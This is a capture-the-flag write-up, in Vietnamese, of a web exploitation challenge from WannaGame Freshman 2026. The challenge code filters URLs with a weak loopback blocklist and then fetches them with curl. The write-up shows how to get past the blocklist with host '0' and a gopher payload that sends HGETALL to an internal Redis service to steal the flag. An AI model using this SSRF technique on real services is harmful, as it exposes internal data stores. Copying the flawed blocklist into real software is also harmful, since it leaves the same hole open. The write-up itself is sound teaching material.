# TIU

| Competition | WannaGame Freshman 2026 |
| ----------- | ----------------------- |
| Category    | Web Exploitation        |

## Solution

Cơ bản bài này là tìm cách bypass SSRF filter và dùng gopher protocol để tương tác với redis service.

```python
BLOCKED = ("localhost", "0.0.0.0", "::1", "127.", "0177.", "0x7f", "::ffff:", "0:0:0:0:0:0:0:1", "2130706433", "017700000001")

def is_blocked(url):
    host = urlparse(url).hostname
    if not host:
        return True
    host = host.lower()
    return any(blocked in host for blocked in BLOCKED)

@app.get("/image")
def image():
    url = request.args.get("url")
    if not url:
        return {"error": "missing url parameter"}, 400

    if is_blocked(url):
        return {"error": "url blocked"}, 403

    p = subprocess.run(["curl", "-s", "--max-time", "5", "-w", "%{stderr}%{http_code}|%{content_type}", "--", url], capture_output=True)
    code, _, ctype = p.stderr.decode().partition("|")

    if not p.stdout and not ctype:
        return {"error": "curl failed"}, 502

    return p.stdout, int(code) if code.isdigit() and int(code) > 0 else 200, {"Content-Type": ctype or "application/octet-stream"}

```

Đầu tiên ứng dụng kiểm tra url sau đó mới thực hiện curl.

Với hàm `is_blocked()` trên, vì nó chỉ lấy host bằng `urlparse.hostname` và check thông qua blacklist nên ta có nhiều cách để bypass:

- Tìm host không có trong blacklist
- Tìm url làm `urlparse` và `curl` trả về host khác nhau
- DNS Rebinding

Đơn giản nhất là ta thấy dùng blacklist chặn khá nhiều nhưng vẫn miss những hostname như: `0`

Như vậy, ta có thể SSRF để tương tác với Redis service thông qua gopher protocol: `gopher://0:6379/_<command>`

```python
def main():
    client = redis.Redis.from_url(REDIS_URL, decode_responses=True)

    if not client.exists("posts"):
        client.set("posts", json.dumps(POSTS, ensure_ascii=False))

    if not client.exists("flags"):
        client.hset("flags", secrets.token_hex(8), FLAG)
```

Do trong `init.py`, ứng dụng dùng `hset` để thêm flag vào redis nên ta dùng command `HGETALL flags` để lấy ra flag.

Payload: `gopher://0:6379/_HGETALL%2520flags`

Ở dây, `%25` tương đương với `%` sau url-decode, khi đó url được truyền vào lệnh `curl` sẽ là: `gopher://0:6379/_HGETALL%20flags`

### Flag:

```text
W1{n1c3_7rY_d1ddy}
```
